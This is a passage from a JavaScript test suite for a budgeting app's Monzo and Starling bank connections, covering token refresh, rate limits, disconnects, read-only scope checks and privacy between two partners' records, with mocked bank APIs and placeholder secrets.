ok("engine views run on synced bank data", Array.isArray(B.coming(dbP, "ethan", "2026-11-17", 14)) && B.planFor(dbP, "ethan", perP).lines.length > 0 && !!B.budgetState(dbP, "ethan", perP)["e-fuel"]);
near("bank spending counts against the budget", B.budgetState(dbP, "ethan", perP)["e-fuel"].spent, 28.5);

// ================= tokens: refresh, 401/403, 429 =================
const tokE = () => JSON.parse(F.env.userProps.BANK_TOKEN_ethan);
delete monzo.tokens[SECRET.access1];   // the access token runs out early
NOW += 15 * 60000; c.bankPoll();
ok("an expired access token is refreshed", tokE().access === SECRET.access2 && tokE().refresh === SECRET.refresh2 && !call({key: kE, action: "bank.status"}).bank.needsReconnect);
monzo.rate = true; const n429 = reqs.length;
NOW += 15 * 60000; c.bankPoll();
s = call({key: kE, action: "bank.status"}).bank;
ok("429: backs off", /slow down/.test(s.lastError) && !s.needsReconnect && s.connected);
const n429b = reqs.length; NOW += 15 * 60000; c.bankPoll();
ok("and the next poll waits", reqs.length === n429b, reqs.length - n429b);
monzo.rate = false; NOW += 3 * 3600000; c.bankPoll();
ok("then carries on", !call({key: kE, action: "bank.status"}).bank.lastError);
// the 90 days are up: Monzo refuses, refresh refuses too
monzo.tokens = {}; monzo.refreshes = {};
const keep = rows(F, "transactions").length;
NOW += 15 * 60000; c.bankPoll();
s = call({key: kE, action: "bank.status"}).bank;
ok("401/403: needs reconnecting", s.needsReconnect && !s.connected && /reconnect/i.test(s.lastError), s);
ok("data kept", rows(F, "transactions").length === keep);
const nRe = reqs.length; NOW += 15 * 60000; c.bankPoll();
ok("no more polling until reconnected", reqs.length === nRe);
ok("sync now says so", call({key: kE, action: "bank.syncNow"}).ok === false);
// reconnecting after the 90 days doesn't need the client details again
const reAu = call({key: kE, action: "bank.monzo.authUrl"});
ok("a connection that needs reconnecting can sign in again", reAu.ok && /state=/.test(reAu.url));
monzo.refreshes = {};
html = cb({code: SECRET.code, state: new URL(reAu.url).searchParams.get("state")});
ok("and is connected again", /Budgie is connected to Monzo/.test(html) && call({key: kE, action: "bank.status"}).bank.connected === true && JSON.parse(F.env.userProps.BANK_TOKEN_ethan).access === SECRET.access1, call({key: kE, action: "bank.status"}).bank);
ok("a working connection can't be signed in over", call({key: kE, action: "bank.monzo.authUrl"}).ok === false);

// ================= disconnect =================
monzo.tokens[SECRET.access2] = true; F.env.userProps.BANK_TOKEN_ethan = JSON.stringify(Object.assign(tokE(), {access: SECRET.access2, expiresAt: NOW + 3600000}));
const dc = call({key: kE, action: "bank.disconnect"});
ok("disconnect", dc.ok && !F.env.userProps.BANK_TOKEN_ethan && !F.env.userProps.BANK_CLIENT_ethan);
ok("Monzo logout called", reqs.some(r => r.method === "post" && r.url === "https://api.monzo.com/oauth2/logout") && !monzo.tokens[SECRET.access2]);
ok("imported rows stay", rows(F, "transactions").length === keep);
ok("status after disconnect", call({key: kE, action: "bank.status"}).bank.needsSetup === true);
ok("review count is the rows still to check", call({key: kE, action: "bank.status"}).bank.review === rows(F, "transactions").filter(r => r.person === "ethan" && r.review === true && !r.deleted).length && call({key: kE, action: "bank.status"}).bank.review >= 4, [call({key: kE, action: "bank.status"}).bank.review, rows(F, "transactions").filter(r => r.person === "ethan" && r.review === true && !r.deleted).length, [...new Set(rows(F, "transactions").map(r => typeof r.review + ":" + r.review))]]);

// ================= Starling =================
ok("a token that can pay is refused", /more than Budgie needs/.test(call({key: kS, action: "bank.starling.setToken", token: SECRET.starlingWrite}).error) && !F.env.userProps.BANK_TOKEN_sophie);
ok("a token missing boxes is refused", /missing/.test(call({key: kS, action: "bank.starling.setToken", token: SECRET.starlingThin}).error) && !F.env.userProps.BANK_TOKEN_sophie);
ok("a wrong token is refused", call({key: kS, action: "bank.starling.setToken", token: "sl-not-a-real-token-at-all-000"}).ok === false && !F.env.userProps.BANK_TOKEN_sophie);
const sst = call({key: kS, action: "bank.starling.setToken", token: SECRET.starling});
ok("a read-only token is taken and imported", sst.ok === true && !sst.note && F.env.userProps.BANK_TOKEN_sophie, sst);
s = call({key: kS, action: "bank.status"}).bank;
ok("Starling accounts and Spaces (no Spaces box: skipped quietly)", s.provider === "starling" && s.connected && s.reapproveBy === "" && JSON.stringify(s.accounts.map(a => [a.extId, a.kind, a.balance])) === JSON.stringify([["sacc-0001", "main", 175], ["goal-rent", "space", 525], ["goal-savings", "space", 120]]), s);
tx = rows(F, "transactions");
const sb = (id) => tx.find(r => r.id === "bk-starling-" + id);
ok("Starling payment", sb("sfi-aldi") && sb("sfi-aldi").amount === 23.1 && sb("sfi-aldi").person === "sophie" && sb("sfi-aldi").account === "s-main" && sb("sfi-aldi").budget === "s-food" && sb("sfi-aldi").source === "starling", sb("sfi-aldi"));
ok("Starling refund", sb("sfi-refund") && sb("sfi-refund").amount === -5);
ok("declined and upcoming skipped", !sb("sfi-declined") && !sb("sfi-upcoming"));
ok("the planned rent share isn't a payment", !sb("sfi-rentshare"));
ok("unmapped Space: no move", !rows(F, "moves").some(m => m.id === "bk-starling-sfi-goal"));
ok("Starling balance", (rows(F, "valuations").find(v => v.id === "bk-sacc-0001-" + new Intl.DateTimeFormat("en-CA", {timeZone: "Europe/London"}).format(new RealDate(NOW))) || {}).note === "from Starling");
ok("map Sophie's Space", call({key: kS, action: "bank.map", extId: "goal-savings", account: "s-savings"}).ok);
NOW += 15 * 60000; c.bankPoll();
const gm = rows(F, "moves").find(m => m.id === "bk-starling-sfi-goal");
ok("then the Space move comes in", gm && gm.from === "s-main" && gm.to === "s-savings" && gm.amount === 50 && gm.key === "bank:sfi-goal", gm);
E.sync();
ok("Sophie's private payment never reaches Ethan, not even its id", !E.T.transactions.some(r => /^bk-starling-/.test(r.id) && r.id !== "bk-starling-sfi-aldi-split") && !JSON.stringify(E.T).includes("Private Shop"), E.T.transactions.filter(r => /starling/.test(r.id)));
ok("nor her bank balances", !E.T.valuations.some(v => /^bk-sacc/.test(v.id)));
// Sophie marks her Aldi shop as split, then changes her mind: Ethan's phone gets it, then drops it
call({key: kS, ops: [{op: "put", table: "transactions", row: {id: "bk-starling-sfi-aldi", split: "half", review: false}}]});
E.sync();
ok("a bank payment Sophie splits reaches Ethan", E.T.transactions.some(r => r.id === "bk-starling-sfi-aldi" && r.split === "half"));
NOW += 60000; call({key: kS, ops: [{op: "put", table: "transactions", row: {id: "bk-starling-sfi-aldi", split: ""}}]});
E.sync();
ok("and leaves his phone when she unsplits it", !B.load(E.T).transactions.some(r => r.id === "bk-starling-sfi-aldi"));
ok("still nothing about her other payments", !E.T.transactions.some(r => /^bk-starling-/.test(r.id) && r.id !== "bk-starling-sfi-aldi"));
ok("Ethan's key can't see Sophie's bank", call({key: kE, action: "bank.status"}).bank.provider === "");
ok("Ethan can't map Sophie's Space", call({key: kE, action: "bank.map", extId: "goal-rent", account: "e-bills"}).ok === false);

// ================= review fixes: squatted ids, Peckish, pending holds, payday ticks, history, stale phones =================
const freshMonzo = () => { monzo.tokens = {}; monzo.refreshes = {}; monzo.rate = false; monzo.approved = true; monzo.historyClosed = false; monzo.pageDelay = 0; monzo.closeAfter = 0; monzo.strictCursor = false; monzo.txCalls = 0; };
// connect Monzo for Ethan in an environment, with the pots mapped
const connectMonzo = (G, map) => {
  G.call({key: G.kE, action: "bank.monzo.setClient", clientId: CLIENT_ID, clientSecret: SECRET.clientSecret});
  const st = new URL(G.call({key: G.kE, action: "bank.monzo.authUrl"}).url).searchParams.get("state");
  const o = G.c.doGet({parameter: {code: SECRET.code, state: st}}); responses.push(o.getContent ? o.getContent() : o.text);
  if (map) { Object.keys(map).forEach(ext => G.call({key: G.kE, action: "bank.map", extId: ext, account: map[ext]})); NOW += 60000; G.call({key: G.kE, action: "bank.syncNow"}); }
};
const grow = (G, t) => { G.c.CACHE_ = {}; return G.c.readTable_(t).rows; };
{
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z");
  monzo.txns = monzoData(planned).concat([
    mtx("tx_hold", "2026-11-16", -5000, {merchant: merchant("Hotel Stay", "holidays"), category: "holidays", pending: true}),
    mtx("tx_hold2", "2026-11-05", -2500, {merchant: merchant("Car Hire", "transport"), category: "transport", pending: true})
  ]);
  const G = bankEnv(t => {
    // Sophie has her own one-off item called "e" (so an id can start like one of Ethan's), and split a Peckish shop half
    t.bills.push({id: "e", person: "sophie", name: "Odd", amount: 1, account: "s-main", unit: "once", start: "2026-12-01"});
    t.transactions.push({id: "t-pk-shop1", date: "2026-11-02", person: "sophie", amount: 60, budget: "s-food", account: "s-main", note: "Sainsbury's big shop", source: "peckish", split: "half"});
  });
  // S4: Sophie tries to take the ids Ethan's import and settings will need
  const sq = G.call({key: G.kS, ops: [
    {op: "put", table: "exceptions", row: {id: "x-e-pay-2026-10-29-amount", item: "e", date: "2026-10-29", action: "amount", amount: 1}},
    {op: "put", table: "exceptions", row: {id: "x-e-pay-2026-10-29-bank-ethan", item: "e", date: "2026-10-29", action: "amount", amount: 1}},
    {op: "put", table: "settings", row: {id: "ethan:share.totals", person: "sophie", key: "share.totals", value: "false"}},
    {op: "put", table: "transactions", row: {id: "bk-monzo-tx_tesco", date: "2026-11-01", person: "sophie", amount: 1}},
    {op: "put", table: "moves", row: {id: "bk-monzo-tx_potbills", date: "2026-10-29", person: "sophie", from: "s-main", to: "s-rent", amount: 1}},
    {op: "put", table: "exceptions", row: {id: "x-e-2026-12-01-skip", item: "e", date: "2026-12-01", action: "skip"}}
  ]});
  ok("S4: Sophie can't take Ethan's ids (her own change still saves)", sq.ok && sq.rejected.map(x => x.i).join() === "0,1,2,3,4" && sq.applied.map(x => x.id).join() === "x-e-2026-12-01-skip", sq.rejected);
  // (someone else's ids get the same answer as their rows do, so the answer never says whether something of theirs exists)
  ok("S4: the reasons say why", /can't change that change to one date/.test(sq.rejected[0].error) && /can't change that setting/.test(sq.rejected[2].error) && /bank feed/.test(sq.rejected[3].error), sq.rejected);
  // a squatted id typed straight into the sheet still doesn't stop Ethan's import
  const exSh = G.env.sheets.exceptions, exHead = exSh.getRange(1, 1, 1, exSh.getLastColumn()).getValues()[0];
  exSh.appendRow(exHead.map(h => ({id: "x-e-pay-2026-10-29-bank-ethan", item: "e", date: "2026-10-29", action: "amount", amount: 1})[h] ?? ""));
  const txSh = G.env.sheets.transactions, txHead = txSh.getRange(1, 1, 1, txSh.getLastColumn()).getValues()[0];
  txSh.appendRow(txHead.map(h => ({id: "bk-monzo-tx_tesco", date: "2026-11-01", person: "sophie", amount: 1})[h] ?? ""));
  connectMonzo(G, {pot_bills: "e-bills", pot_food: ""});
  const sg = G.call({key: G.kE, action: "bank.status"}).bank;
  ok("S4: Ethan's import runs anyway", sg.connected && !sg.lastError && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_friend"), sg);
  ok("S4: the squatted rows are left alone and logged", grow(G, "exceptions").find(r => r.id === "x-e-pay-2026-10-29-bank-ethan").amount === 1 && grow(G, "transactions").find(r => r.id === "bk-monzo-tx_tesco").person === "sophie" && G.env.logs.some(l => /skipped .*x-e-pay-2026-10-29-bank-ethan/.test(l)), G.env.logs.filter(l => /skipped/.test(l)));
  ok("S4: Ethan's settings id is still his to use", G.call({key: G.kE, ops: [{op: "put", table: "settings", row: {id: "ethan:share.totals", person: "ethan", key: "share.totals", value: "true"}}]}).applied.length === 1);
  // C1: Sophie's half-split Peckish shop is the Sainsbury's Ethan's bank paid
  const shop = grow(G, "transactions").find(r => r.id === "t-pk-shop1");
  const bkS = grow(G, "transactions").find(r => r.id === "bk-monzo-tx_sainsburys");
  ok("C1: a half-split Peckish shop the partner logged waits, unchanged, for the payer to check their bank payment", shop.person === "sophie" && !shop.bankId && shop.amount === 60 && shop.split === "half" && bkS && bkS.person === "ethan" && bkS.account === "e-main" && bkS.amount === 62.4 && bkS.split === "" && bkS.splitHint !== "half" && bkS.review === true, {shop, bkS});   // the partner's rows are never looked at
  // C2: a hold that goes to nothing, and one that disappears
  ok("C2: pending holds imported", grow(G, "transactions").some(r => r.id === "bk-monzo-tx_hold" && !r.deleted) && grow(G, "transactions").some(r => r.id === "bk-monzo-tx_hold2" && !r.deleted));
  monzo.txns.find(t => t.id === "tx_hold").amount = 0;
  monzo.txns = monzo.txns.filter(t => t.id !== "tx_hold2");
  NOW += 15 * 60000; G.c.bankPoll();
  ok("C2: a hold that went to £0 is removed", grow(G, "transactions").find(r => r.id === "bk-monzo-tx_hold").deleted === true);
  ok("C2: a week-old hold that vanished is removed", grow(G, "transactions").find(r => r.id === "bk-monzo-tx_hold2").deleted === true);
  // C3: the bank ticked the LISA payday move; the app ticks it too
  const tick = G.call({key: G.kE, ops: [{op: "put", table: "moves", row: {id: "mv-app-1", date: "2026-10-29", person: "ethan", from: "e-main", to: "e-lisa", amount: 300, key: "pay:2026-10-29:e-lisa"}}]});
  const copy = grow(G, "moves").find(r => r.id === "mv-app-1");
  ok("C3: a second tick of the same payday move is kept as a copy, not counted", tick.applied.length === 1 && copy.deleted === true && /Same payday move as bk-monzo-tx_moneybox/.test(copy.note), copy);
  const dbG = B.load((() => { G.c.CACHE_ = {}; return G.c.allTables_(); })(), "2026-11-17");
  near("C3: the LISA got £300 once", B.balances(dbG, "2026-11-17")["e-lisa"] - B.balances(dbG, "2026-10-28")["e-lisa"], 300);
  // C5: a phone that's behind sends an old copy of a bank row
  const E2 = G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "bk-monzo-tx_friend", amount: 1, date: "2020-01-01", account: "e-car", bankId: "forged", deleted: false, person: "ethan", budget: "e-fun", note: "Paid Sam back for tickets", review: false}}]});
  const fr = grow(G, "transactions").find(r => r.id === "bk-monzo-tx_friend");
  ok("C5: the phone can change what it's for, the note and the review", E2.applied.length === 1 && fr.budget === "e-fun" && fr.note === "Paid Sam back for tickets" && fr.review === false);
  ok("C5: but not the amount, date, account or bank link", fr.amount === 20 && fr.date === "2026-11-06" && fr.account === "e-main" && fr.bankId === "tx_friend", fr);
  G.call({key: G.kE, ops: [{op: "delete", table: "transactions", id: "bk-monzo-tx_friend"}]});
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "bk-monzo-tx_friend", deleted: false, note: "back"}}]});
  // (Undo after deleting it: the one who took it off can bring it back; one the bank feed took off stays off)
  ok("C5: a phone can dismiss a bank row, and bring back one it dismissed itself (Undo)", grow(G, "transactions").find(r => r.id === "bk-monzo-tx_friend").deleted === false);
  G.call({key: G.kE, ops: [{op: "delete", table: "transactions", id: "bk-monzo-tx_friend"}]});
  ok("C5: and dismiss it again", grow(G, "transactions").find(r => r.id === "bk-monzo-tx_friend").deleted === true);
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "bk-monzo-tx_hold", note: "edited first", deleted: false}}]});
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "bk-monzo-tx_hold", deleted: false}}]});
  const held = grow(G, "transactions").find(r => r.id === "bk-monzo-tx_hold");
  ok("C5: a phone can't bring back one the bank feed took off, even after changing it", held.deleted === true && held.by === "bank", held);
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "t-own-1", date: "2026-11-10", person: "ethan", amount: 4, budget: "e-fun", bankId: "tx_tesco"}}]});
  ok("C5: a phone can't link its own row to the bank", !grow(G, "transactions").find(r => r.id === "t-own-1").bankId);
  NOW += 15 * 60000; G.c.bankPoll();
  ok("C5: and the next import doesn't undo the phone's choices", grow(G, "transactions").find(r => r.id === "bk-monzo-tx_friend").deleted === true);
}
// C4: the first full read is refused because the 5 minutes are up: Budgie reads 89 days instead
{
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned); monzo.historyClosed = true;
  const H = bankEnv();
  const n0 = reqs.length;
  connectMonzo(H);
  let sh = H.call({key: H.kE, action: "bank.status"}).bank;
  ok("C4: just after sign-in a refused full read waits", sh.waitingForApproval && !sh.needsReconnect, sh);
  NOW += 6 * 60000; H.c.bankPendingImports();
  sh = H.call({key: H.kE, action: "bank.status"}).bank;
  ok("C4: after 5 minutes it falls back to the last 90 days", sh.connected && !sh.waitingForApproval && sh.note === "Monzo only lets Budgie read the last 90 days now" && grow(H, "transactions").some(r => r.id === "bk-monzo-tx_tesco"), sh);
  const since = reqs.slice(n0).filter(r => /\/transactions\?/.test(r.url) && /since=20/.test(r.url)).map(r => decodeURIComponent(r.url.match(/since=([^&]+)/)[1]));
  ok("C4: that read asked for 89 days", since.length && Math.round((NOW - RealDate.parse(since[since.length - 1])) / 86400000) === 89, since);
  NOW += 15 * 60000; const n1 = reqs.length; H.c.bankPoll();
  ok("C4: and then it doesn't try the full history again", !reqs.slice(n1).some(r => /\/transactions\?/.test(r.url) && !/since=/.test(r.url)));
}
// S2: secrets an earlier version kept with the script move to the owner's User Properties
{
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const M = bankEnv();
  M.env.props.BANK_CLIENT_ethan = JSON.stringify({id: CLIENT_ID, secret: SECRET.clientSecret});
  M.env.props["BANK_OAUTH_" + "b".repeat(64)] = JSON.stringify({person: "ethan", state: "b".repeat(64), exp: NOW + 60000});
  M.call({key: M.kE, action: "bank.status"});
  ok("S2: moved out of Script Properties", !Object.keys(M.env.props).some(k => /^BANK_(TOKEN|CLIENT|OAUTH)_/.test(k)) && M.env.userProps.BANK_CLIENT_ethan && M.env.userProps["BANK_OAUTH_" + "b".repeat(64)]);
  // S5: the rotated refresh token is saved even if saving fails at first
  connectMonzo(M);
  const up = M.c.PropertiesService.getUserProperties; let failTok = 0;
  M.c.PropertiesService.getUserProperties = () => { const s = up(); const set = s.setProperty; s.setProperty = (k, v) => { if (k === "BANK_TOKEN_ethan" && failTok > 0) { failTok--; throw new Error("Service invoked too many times"); } return set(k, v); }; return s; };
  const tokM = () => JSON.parse(M.env.userProps.BANK_TOKEN_ethan);
  M.env.userProps.BANK_TOKEN_ethan = JSON.stringify(Object.assign(tokM(), {expiresAt: NOW - 1}));
  failTok = 2; NOW += 15 * 60000; M.c.bankPoll();
  ok("S5: refresh token saved on a retry", tokM().refresh === SECRET.refresh2 && !M.call({key: M.kE, action: "bank.status"}).bank.needsReconnect);
  M.env.userProps.BANK_TOKEN_ethan = JSON.stringify(Object.assign(tokM(), {expiresAt: NOW - 1}));
  failTok = 99; NOW += 15 * 60000; M.c.bankPoll(); failTok = 0;
  ok("S5: if it can't be saved, it waits beside the old record", M.env.userProps.BANK_TOKEN_NEXT_ethan && JSON.parse(M.env.userProps.BANK_TOKEN_NEXT_ethan).refresh === "ref-ETHAN-3-ffffffff" && tokM().refresh === SECRET.refresh2);
  NOW += 15 * 60000; M.c.bankPoll();
  ok("S5: and is picked up next time", tokM().refresh === "ref-ETHAN-3-ffffffff" && !M.env.userProps.BANK_TOKEN_NEXT_ethan && !M.call({key: M.kE, action: "bank.status"}).bank.needsReconnect, M.call({key: M.kE, action: "bank.status"}).bank);
  ok("S5: disconnecting tells the owner", (M.call({key: M.kE, action: "bank.disconnect"}), M.env.mail.some(m => /the bank was disconnected/.test(m.body))));
}
// S8: exactly the read scopes Budgie uses; checked again every day. C9: spending Space payments by category
{
  NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const I = bankEnv();
  starling.identity[SECRET.starlingPayee] = ["account-list:read", "balance:read", "transaction:read", "payee:read"];
  ok("S8: a read scope Budgie doesn't use is refused too", /more than Budgie needs \(payee:read\)/.test(I.call({key: I.kS, action: "bank.starling.setToken", token: SECRET.starlingPayee}).error));
  starling.identity[SECRET.starlingOdd] = ["account-list:read", "balance:read", "transaction:read", "Space:Read"];
  ok("S8: and an oddly written one", I.call({key: I.kS, action: "bank.starling.setToken", token: SECRET.starlingOdd}).ok === false);
  starling.identity[SECRET.starlingSpaces] = ["account-list:read", "balance:read", "transaction:read", "savings-goal:read", "space:read"];
  starling.feed.push(sfi("sfi-funspend", "2026-11-06", 1200, "OUT", {categoryUid: "scat-fun", counterPartyName: "Bowling", spendingCategory: "ENTERTAINMENT"}));
  ok("S8: the full read-only set is fine", I.call({key: I.kS, action: "bank.starling.setToken", token: SECRET.starlingSpaces}).ok === true);
  ok("S5: Starling can't be changed while connected", /Disconnect Starling first/.test(I.call({key: I.kS, action: "bank.starling.setToken", token: SECRET.starling}).error));
  ok("C9: a spending Space is listed", I.call({key: I.kS, action: "bank.status"}).bank.accounts.some(a => a.extId === "space-fun" && a.kind === "space"));
  I.call({key: I.kS, action: "bank.map", extId: "space-fun", account: "s-rent"}); NOW += 60000; I.call({key: I.kS, action: "bank.syncNow"});
  ok("C9: its payments go to the account it's mapped to", (grow(I, "transactions").find(r => r.id === "bk-starling-sfi-funspend") || {}).account === "s-rent", grow(I, "transactions").find(r => r.id === "bk-starling-sfi-funspend"));
  // a day later the token can suddenly do something else: Budgie disconnects it
  starling.identity[SECRET.starlingSpaces] = starling.identity[SECRET.starlingSpaces].concat(["pay-local:create"]);
  NOW += 25 * 3600000; I.c.bankPoll();
  const si = I.call({key: I.kS, action: "bank.status"}).bank;
  ok("S8: scopes changed: disconnected, with the reason", si.needsSetup && !I.env.userProps.BANK_TOKEN_sophie && /can do something different now/.test(si.lastError), si);
  ok("S8: and the owner is told", I.env.mail.some(m => /Sophie's bank connection/.test(m.subject) && /disconnected/.test(m.body)));
  starling.feed = starling.feed.filter(f => f.feedItemUid !== "sfi-funspend");
}

// ================= second security review: disconnect races, real log-out, one Monzo user, own accounts only, no £0 =================
{
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  ok("R2: connected for the race test", !!G.env.userProps.BANK_TOKEN_ethan);
  // a refresh that's on its way when Ethan disconnects: the new token is never kept
  const tk = JSON.parse(G.env.userProps.BANK_TOKEN_ethan);
  const realFetch = G.c.UrlFetchApp.fetch;
  G.c.UrlFetchApp.fetch = (url, params) => {
    const r = realFetch(url, params);
    if (/oauth2\/token/.test(url) && params.payload && params.payload.grant_type === "refresh_token") { G.c.UrlFetchApp.fetch = realFetch; G.c.bankDisconnect_("ethan"); }   // the tap lands mid-refresh
    return r;
  };
  try { G.c.monzoRefresh_("ethan", tk); } catch (e) {}
  G.c.UrlFetchApp.fetch = realFetch;
  ok("R2: a refresh that finishes after a disconnect isn't saved", !G.env.userProps.BANK_TOKEN_ethan && !G.env.userProps.BANK_TOKEN_NEXT_ethan && !G.env.userProps.BANK_CLIENT_ethan);
  ok("R2: and its new session is ended at Monzo", Object.keys(monzo.tokens).length === 0, Object.keys(monzo.tokens));
  ok("R2: status says disconnected", G.call({key: G.kE, action: "bank.status"}).bank.connected === false);
}
{
  // disconnecting with an expired token still logs out at Monzo (refresh first, then log out)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const tk = JSON.parse(G.env.userProps.BANK_TOKEN_ethan); delete monzo.tokens[tk.access];   // the access token has expired at Monzo
  const before = reqs.length;
  ok("R3: disconnect works", G.call({key: G.kE, action: "bank.disconnect"}).ok === true && !G.env.userProps.BANK_TOKEN_ethan);
  const after = reqs.slice(before).map(r => r.method + " " + new URL(r.url).pathname);
  ok("R3: an expired token is refreshed, then logged out", after.indexOf("post /oauth2/token") >= 0 && after.lastIndexOf("post /oauth2/logout") > after.indexOf("post /oauth2/token") && Object.keys(monzo.tokens).length === 0, after);
}
{
  // reconnecting with a different Monzo account is turned away
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  ok("R6: the Monzo user is remembered", JSON.parse(G.env.userProps.BANK_TOKEN_ethan).userId === "user_00009ETHAN");
  const s0 = JSON.parse(G.env.props.BANK_STATUS_ethan); s0.needsReconnect = true; G.env.props.BANK_STATUS_ethan = JSON.stringify(s0);
  const st = new URL(G.call({key: G.kE, action: "bank.monzo.authUrl"}).url).searchParams.get("state");
  const realFetch = G.c.UrlFetchApp.fetch;
  G.c.UrlFetchApp.fetch = (url, params) => { const r = realFetch(url, params); if (/oauth2\/token/.test(url) && params.payload.grant_type === "authorization_code") { const j = JSON.parse(r.getContentText()); j.user_id = "user_SOMEONEELSE"; const t = JSON.stringify(j); return {getResponseCode: () => 200, getContentText: () => t, getHeaders: () => ({})}; } return r; };
  const o = G.c.doGet({parameter: {code: SECRET.code, state: st}}), h = o.getContent ? o.getContent() : o.text; responses.push(h);
  G.c.UrlFetchApp.fetch = realFetch;
  ok("R6: a different Monzo account is turned away", /different Monzo account/.test(h) && JSON.parse(G.env.userProps.BANK_TOKEN_ethan).userId === "user_00009ETHAN", h);
  ok("R6: and the owner is told", G.env.mail.some(m => /different Monzo account/.test(m.body)));
}
{
  // a joint account and Flex stay out; one with no balance isn't saved as £0
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const keepAcc = monzo.accounts, keepBal = monzo.balance;
  monzo.accounts = keepAcc.concat([{id: "acc_joint", description: "joint", type: "uk_retail_joint", closed: false}]);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const ask = reqs.filter(r => /\/accounts(\?|$)/.test(r.url)).pop();
  const listed = G.call({key: G.kE, action: "bank.status"}).bank.accounts.map(a => a.extId);
  // (it lists every account, as Monzo does without a filter, and keeps the current account and Flex itself)
  ok("R4: Budgie lists Monzo's accounts and leaves a joint account out", ask && !/account_type=/.test(ask.url) && listed.indexOf("acc_joint") < 0 && listed.indexOf("acc_00009main") >= 0, {ask: ask && ask.url, listed});
  monzo.balance = {currency: "GBP"}; NOW += 86400000; G.call({key: G.kE, action: "bank.syncNow"});
  const today = new Intl.DateTimeFormat("en-CA", {timeZone: "Europe/London"}).format(new RealDate(NOW));
  ok("R8: no balance from the bank: no £0 valuation", !grow(G, "valuations").some(v => v.id === "bk-acc_00009main-" + today));
  monzo.accounts = keepAcc; monzo.balance = keepBal;
}

{
  // one lock for the phone and the poll: the owner's user lock (a web app gets no document lock, as in real Apps Script)
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv(); connectMonzo(G, {acc_00009main: "e-main"});
  const used = [], L0 = () => ({waitLock: () => {}, tryLock: () => true, releaseLock: () => {}});
  let busy = false;
  G.c.LockService = {getScriptLock: L0, getDocumentLock: () => null, getUserLock: () => ({tryLock: () => { used.push("user"); return !busy; }, waitLock: () => {}, releaseLock: () => {}})};
  NOW += 31000; G.call({key: G.kE, action: "bank.syncNow"}); G.c.bankPoll();
  ok("R2b: the phone's sync and the 15-minute poll take the same lock", used.length >= 2 && used.every(x => x === "user"), used);
  // a busy lock when Monzo sends you back keeps the sign-in, so reloading the page finishes it
  const s0 = JSON.parse(G.env.props.BANK_STATUS_ethan); s0.needsReconnect = true; G.env.props.BANK_STATUS_ethan = JSON.stringify(s0);
  const st = new URL(G.call({key: G.kE, action: "bank.monzo.authUrl"}).url).searchParams.get("state");
  busy = true; let o = G.c.doGet({parameter: {code: SECRET.code, state: st}}); busy = false;
  ok("R2b: a busy moment doesn't use up the sign-in", /busy/.test(o.getContent ? o.getContent() : o.text) && !!G.env.userProps["BANK_OAUTH_" + st]);
  o = G.c.doGet({parameter: {code: SECRET.code, state: st}});
  ok("R2b: and opening it again connects", /connected to Monzo/.test(o.getContent ? o.getContent() : o.text));
}

// ================= third security review =================
{
  // P1: a partner can't use a made-up "Peckish" shop to find out about the other's private bank payments
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv();
  const pkS = JSON.parse(Buffer.from(G.c.appLink("sophie", "peckish").split("#connect=")[1], "base64url").toString()).k;
  // with her own Budgie key: any id, source "peckish", split half, aimed at Ethan's payment to a friend (£20 on 6 Nov)
  const p1 = G.call({key: G.kS, ops: [{op: "put", table: "transactions", row: {id: "probe-1", date: "2026-11-06", person: "sophie", amount: 21, budget: "s-food", account: "s-main", split: "half", note: "Sam Smith", source: "peckish"}}]});
  // with her Peckish key: a shop with a made-up name, aimed at Ethan's £18 Deliveroo
  const p2 = G.call({key: pkS, ops: [{op: "put", table: "transactions", row: {id: "t-pk-probe2", date: "2026-11-01", person: "sophie", amount: 17, budget: "s-food", account: "s-main", split: "half", note: "Groceries", source: "peckish"}}]});
  // a real shared shop: Sophie logs the Tesco shop in Peckish, Ethan's card paid it
  const p3 = G.call({key: pkS, ops: [{op: "put", table: "transactions", row: {id: "t-pk-tesco", date: "2026-11-01", person: "sophie", amount: 44, budget: "s-food", account: "s-main", split: "half", note: "Tesco big shop", source: "peckish"}}]});
  ok("P1: the probes were saved", p1.applied.length === 1 && p2.applied.length === 1 && p3.applied.length === 1, [p1, p2, p3]);
  const S = phone(G, G.kS); S.sync();
  connectMonzo(G, {acc_00009main: "e-main"});
  const t1 = grow(G, "transactions"), r1 = t1.find(r => r.id === "probe-1"), r2 = t1.find(r => r.id === "t-pk-probe2"), r3 = t1.find(r => r.id === "t-pk-tesco");
  ok("P1: a row Peckish didn't make is never linked to the partner's bank payment", r1.person === "sophie" && !r1.bankId && r1.amount === 21 && t1.some(r => r.id === "bk-monzo-tx_friend" && r.person === "ethan"), r1);
  ok("P1: a Peckish shop that doesn't name the same shop isn't linked either", r2.person === "sophie" && !r2.bankId && r2.amount === 17 && t1.some(r => r.id === "bk-monzo-tx_deliveroo"), r2);
  const e3 = t1.find(r => r.id === "bk-monzo-tx_tesco");
